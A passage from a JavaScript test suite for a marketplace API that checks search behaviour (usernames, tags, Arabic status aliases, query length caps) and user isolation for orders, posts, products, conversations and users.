        ordSearchTitle.json.items[0].id === 'ord_buy_01' &&
        ordSearchAtSeller.status === 200 &&
        ordSearchAtSeller.json?.items?.length === 2 &&
        ordSearchArStatus.json?.items?.length === 2 &&
        ordSearchNoRefund.json?.items?.length === 0 &&
        ordSearchWhitespace.json?.items?.length === 2 &&
        ordSearchIsolated.json?.items?.length === 0 &&
        ordSearchLong.status === 200 &&
        ordSearchLong.json?.items?.length === 0,
      'GET /api/orders?role=buyer&q= supports ID, @sellerUsername, Arabic status aliases, whitespace ignore, 120-char cap, and strict user isolation',
      `byId=${ordSearchById.json?.items?.length} atSeller=${ordSearchAtSeller.json?.items?.length} ar=${ordSearchArStatus.json?.items?.length} refund=${ordSearchNoRefund.json?.items?.length} iso=${ordSearchIsolated.json?.items?.length} title=${ordSearchTitle.json?.items?.length}`
    );

    // PG-A12: GET /api/posts?q=@username, #tag, whitespace, and global availableTags preserved when filtered
    const postByAtUser = await req('GET', '/api/posts?limit=10&q=' + encodeURIComponent('@pg_seller'));
    const postByHashTag = await req('GET', '/api/posts?limit=10&q=' + encodeURIComponent('#legacy_tag_p2'));
    const postByWhitespace = await req('GET', '/api/posts?limit=10&q=%20%20');
    const postFilteredTags = await req('GET', '/api/posts?limit=10&tag=legacy_tag_p2');
    record(
      'PG-A12',
      postByAtUser.status === 200 &&
        postByAtUser.json?.items?.length === 10 &&
        postByAtUser.json?.meta?.total === 25 &&
        postByHashTag.json?.items?.length === 1 &&
        postByHashTag.json.items[0].id === 'post_pg_01' &&
        postByWhitespace.json?.items?.length === 10 &&
        postByWhitespace.json?.meta?.total === 25 &&
        (postFilteredTags.json?.meta?.availableTags || []).includes('legacy_tag_p2'),
      'GET /api/posts supports @username and #tag search, ignores whitespace-only q, and keeps global availableTags',
      `atTotal=${postByAtUser.json?.meta?.total} hash=${postByHashTag.json?.items?.length}`
    );

    // PG-A13: GET /api/products?q=@sellerUsername & sortBy=rating pagination without duplicates
    const prodByAtSeller = await collectAllPages('/api/products?limit=10&sortBy=rating&q=' + encodeURIComponent('@pg_seller'));
    const prodSearchIds = new Set(prodByAtSeller.all.map(p => p.id));
    record(
      'PG-A13',
      prodByAtSeller.ok &&
        prodByAtSeller.all.length === 25 &&
        prodSearchIds.size === 25 &&
        prodByAtSeller.all[0].id === 'prod_pg_01',
      'GET /api/products supports @sellerUsername search with sortBy=rating across multiple pages without duplicates',
      `all=${prodByAtSeller.all.length} first=${prodByAtSeller.all[0]?.id}`
    );

    // PG-A14: GET /api/conversations?q= searches old inner messages[].text with strict participant isolation & keeps unread counts
    const convInnerHit = await req('GET', '/api/conversations?limit=10&q=' + encodeURIComponent('Chat 1'), undefined, { Cookie: buyer.cookieHeader });
    const convInnerIso = await req('GET', '/api/conversations?limit=10&q=' + encodeURIComponent('Chat 1'), undefined, { Cookie: other.cookieHeader });
    const convWs = await req('GET', '/api/conversations?limit=10&q=%20%20', undefined, { Cookie: buyer.cookieHeader });
    record(
      'PG-A14',
      convInnerHit.status === 200 &&
        convInnerHit.json?.items?.some(c => c.id === 'conv_pg_01') &&
        convInnerHit.json?.meta?.unreadSocialSendersCount === 1 &&
        convInnerHit.json?.meta?.unreadMarketSendersCount === 1 &&
        convInnerIso.status === 200 &&
        !convInnerIso.json?.items?.some(c => c.id === 'conv_pg_01') &&
        convWs.json?.items?.length === 10,
      'GET /api/conversations?q= matches old inner message text, enforces participant isolation, and preserves global unread counts',
      `hit=${convInnerHit.json?.items?.map(c => c.id).join(',')} iso=${convInnerIso.json?.items?.map(c => c.id).join(',')}`
    );

    // PG-A15: GET /api/users?q= caps query length at 120 chars without crashing
    const uLongQ = await req('GET', '/api/users?limit=10&q=' + encodeURIComponent('z'.repeat(200)), undefined, { Cookie: buyer.cookieHeader });
    record(
      'PG-A15',
      uLongQ.status === 200 && Array.isArray(uLongQ.json?.items) && uLongQ.json.items.length === 0,
      'GET /api/users handles >120 char query cleanly'
    );

    // PG-A16: GET /api/users?q=@ or @@ must NOT dump all users
    const uAtOnly = await req('GET', '/api/users?limit=20&q=' + encodeURIComponent('@'), undefined, { Cookie: buyer.cookieHeader });
    const uDoubleAt = await req('GET', '/api/users?limit=20&q=' + encodeURIComponent('@@'), undefined, { Cookie: buyer.cookieHeader });
    record(
      'PG-A16',
      uAtOnly.status === 200 && uAtOnly.json?.items?.length === 0 && uDoubleAt.status === 200 && uDoubleAt.json?.items?.length === 0,
      'GET /api/users?q=@ and @@ return empty list instead of dumping all users',
      `at=${uAtOnly.json?.items?.length} doubleAt=${uDoubleAt.json?.items?.length}`
    );

    // PG-A17: GET /api/conversations?q=<ownUsername> must NOT match all conversations (partner-only match)
    const convOwnName = await req('GET', '/api/conversations?limit=20&q=' + encodeURIComponent(buyer.user.username), undefined, { Cookie: buyer.cookieHeader });
    const convPartnerName = await req('GET', '/api/conversations?limit=20&q=' + encodeURIComponent(seller.user.username), undefined, { Cookie: buyer.cookieHeader });
    record(
      'PG-A17',
      convOwnName.status === 200 &&
        convOwnName.json?.items?.length === 0 &&
        convPartnerName.status === 200 &&
        convPartnerName.json?.items?.length > 0,
      'GET /api/conversations?q= matches partner name only, not logged-in user own name',
      `own=${convOwnName.json?.items?.length} partner=${convPartnerName.json?.items?.length}`
    );

    // PG-A18: GET /api/orders?role=buyer&q=<ownUsername> must NOT match all purchases (counterparty-only match)
    const ordOwnBuyer = await req('GET', '/api/orders?limit=20&role=buyer&q=' + encodeURIComponent(buyer.user.username), undefined, { Cookie: buyer.cookieHeader });
    const ordSellerCounterparty = await req('GET', '/api/orders?limit=20&role=buyer&q=' + encodeURIComponent(seller.user.username), undefined, { Cookie: buyer.cookieHeader });
    const ordSingleCharStatus = await req('GET', '/api/orders?limit=20&role=buyer&q=' + encodeURIComponent('م'), undefined, { Cookie: buyer.cookieHeader });
    record(
      'PG-A18',
      ordOwnBuyer.status === 200 &&
        ordOwnBuyer.json?.items?.length === 0 &&
        ordSellerCounterparty.status === 200 &&
        ordSellerCounterparty.json?.items?.length > 0 &&
        ordSingleCharStatus.status === 200 &&
        ordSingleCharStatus.json?.items?.length === 0,
      'GET /api/orders?role=buyer matches counterparty only and ignores 1-char Arabic status false positives',
      `own=${ordOwnBuyer.json?.items?.length} seller=${ordSellerCounterparty.json?.items?.length} char=${ordSingleCharStatus.json?.items?.length}`
    );
  } finally {
    await stopServer();
    try { fs.rmSync(TMP_DATA, { recursive: true, force: true }); } catch {}
  }

  const failed = results.filter(r => !r.ok).length;
  console.log(`\nPAGINATION API SUMMARY: ${results.length - failed} PASS | ${failed} FAIL`);
  if (failed > 0) __suiteExit(1);
}

__runAll('REAL API TESTS', [
  ['auth-security-api', suite_auth_security_api],
  ['image-api', suite_image_api],
  ['unicode-api', suite_unicode_api],
  ['idempotency-api', suite_idempotency_api],
  ['pagination-api', suite_pagination_api]
]);
